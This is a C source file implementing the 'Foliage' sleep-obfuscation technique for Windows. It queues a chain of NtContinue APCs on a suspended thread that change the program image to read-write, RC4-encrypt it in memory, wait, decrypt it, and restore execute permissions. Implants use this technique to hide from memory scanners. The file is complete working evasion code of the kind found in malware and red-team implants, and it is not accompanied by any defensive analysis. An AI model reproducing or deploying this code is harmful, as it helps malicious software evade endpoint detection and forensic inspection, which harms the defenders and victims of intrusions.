#include <main.h>




VOID FoliageSleep(PNTAPIS pNtAPIs, DWORD delay) {

	NTSTATUS status = 0;
	BYTE rnd[16] = { 0 };
	USTRING key = { 0 };
	USTRING programImage = { 0 };
	CONTEXT contexts[7] = { 0 };
	CONTEXT initCtx = { 0 };
	HANDLE hThread = NULL;
	HANDLE hEventSync = NULL;
	DWORD oldProtect = 0;



	printf("\n[+] Starting Foliage sleep\n");

	// Get the image base and size
	PVOID imageBase = GetModuleHandleA(NULL);
	ULONG imageSize = ((PIMAGE_NT_HEADERS)((PBYTE)imageBase + ((PIMAGE_DOS_HEADER)imageBase)->e_lfanew))->OptionalHeader.SizeOfImage;
	printf("[+] Program base: 0x%p, size: %ld\n", imageBase, imageSize);

	// Generate the key
	for (int i = 0; i < 16; i++) {
		rnd[i] = (BYTE)Random32();
	}

	key.Buffer = rnd;
	key.Length = key.MaximumLength = sizeof(rnd);

	programImage.Buffer = (PUCHAR)imageBase;
	programImage.Length = programImage.MaximumLength = imageSize;

	// Create the sync event
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateEvent(&hEventSync, EVENT_ALL_ACCESS, NULL, NotificationEvent, FALSE))) {
		printf("[!] NtCreateEvent failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// Create the execution thread
	if (!NT_SUCCESS(status = pNtAPIs->fnCreateThreadEx(&hThread, THREAD_ALL_ACCESS, NULL, GetCurrentProcess(),
		NULL, NULL, THREAD_FLAGS_SUSPENDED, 0, 0x1000 * 20, 0x1000 * 20, NULL)))
	{
		printf("[!] NtCreateThreadEx failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	printf("[+] Thread created: %p\n", hThread);

	// Capture the context
	initCtx.ContextFlags = CONTEXT_FULL;
	if (!NT_SUCCESS(status = pNtAPIs->fnGetContextThread(hThread, &initCtx))) {
		printf("[!] NtGetContextThread failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	// set return address to NtTestAlert
	*(ULONG_PTR*)initCtx.Rsp = (ULONG_PTR)pNtAPIs->fnNtTestAlert;

	// copy the context
	for (int i = 0; i < ARRAYSIZE(contexts); i++) {
		memcpy(&contexts[i], &initCtx, sizeof(CONTEXT));
	}

	// preparing the contexts chain
	contexts[0].Rip = (ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
	contexts[0].Rcx = (ULONG_PTR)hEventSync;
	contexts[0].Rdx = (ULONG_PTR)FALSE;
	contexts[0].R8 = (ULONG_PTR)NULL;

	// Change the memory protections of the image to RW
	contexts[1].Rip = (ULONG_PTR)VirtualProtect;
	contexts[1].Rcx = (ULONG_PTR)imageBase;
	contexts[1].Rdx = (ULONG_PTR)imageSize;
	contexts[1].R8 = (ULONG_PTR)PAGE_READWRITE;
	contexts[1].R9 = (ULONG_PTR)&oldProtect;


	// Call to SystemFunction02 for encryption
	contexts[2].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
	contexts[2].Rcx = (ULONG_PTR)&programImage;
	contexts[2].Rdx = (ULONG_PTR)&key;

	// waitforsingle object to simulate sleep
	contexts[3].Rip = (ULONG_PTR)WaitForSingleObjectEx; //(ULONG_PTR)pNtAPIs->fnWaitForSingleObject;
	contexts[3].Rcx = (ULONG_PTR)GetCurrentProcess();
	contexts[3].Rdx = (ULONG_PTR)delay;
	contexts[3].R8 = (ULONG_PTR)FALSE;

	// Call to SystemFunction02 for decryption
	contexts[4].Rip = (ULONG_PTR)pNtAPIs->fnEncrypt;
	contexts[4].Rcx = (ULONG_PTR)&programImage;
	contexts[4].Rdx = (ULONG_PTR)&key;

	// Change the memory protection to RX
	contexts[5].Rip = (ULONG_PTR)VirtualProtect;
	contexts[5].Rcx = (ULONG_PTR)imageBase;
	contexts[5].Rdx = (ULONG_PTR)imageSize;
	contexts[5].R8 = (ULONG_PTR)PAGE_EXECUTE_READ;
	contexts[5].R9 = (ULONG_PTR)&oldProtect;

	// Set the end event
	contexts[6].Rip = (ULONG_PTR)ExitThread;
	contexts[6].Rcx = (ULONG_PTR)0;

	printf("[+] Queuing the APC chain\n");
	for (int i = 0; i < ARRAYSIZE(contexts); i++) {
		if (!NT_SUCCESS(status = pNtAPIs->fnQueueApcThread(hThread, (PPS_APC_ROUTINE)pNtAPIs->fnNtContinue, &contexts[i], FALSE, NULL))) {
			printf("[!] NtQueueApcThread failed: 0x%08X\n", status);
			goto _CLEANUP;
		}
	}

	if (!NT_SUCCESS(status = pNtAPIs->fnAlertResumeThread(hThread, NULL))) {
		printf("[!] NtAlertResumeThread failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	printf("[+] Starting the obfuscation chain\n");
	if (!NT_SUCCESS(status = pNtAPIs->fnSignalAndWaitForSingleObject(hEventSync, hThread, TRUE, NULL))) {
		printf("[!] NtSignalAndWaitForSingleObject failed: 0x%08X\n", status);
		goto _CLEANUP;
	}

	printf("[+] Chain finished\n");

_CLEANUP:
	if (hEventSync)
		CloseHandle(hEventSync);
	if (hThread)
		CloseHandle(hThread);
}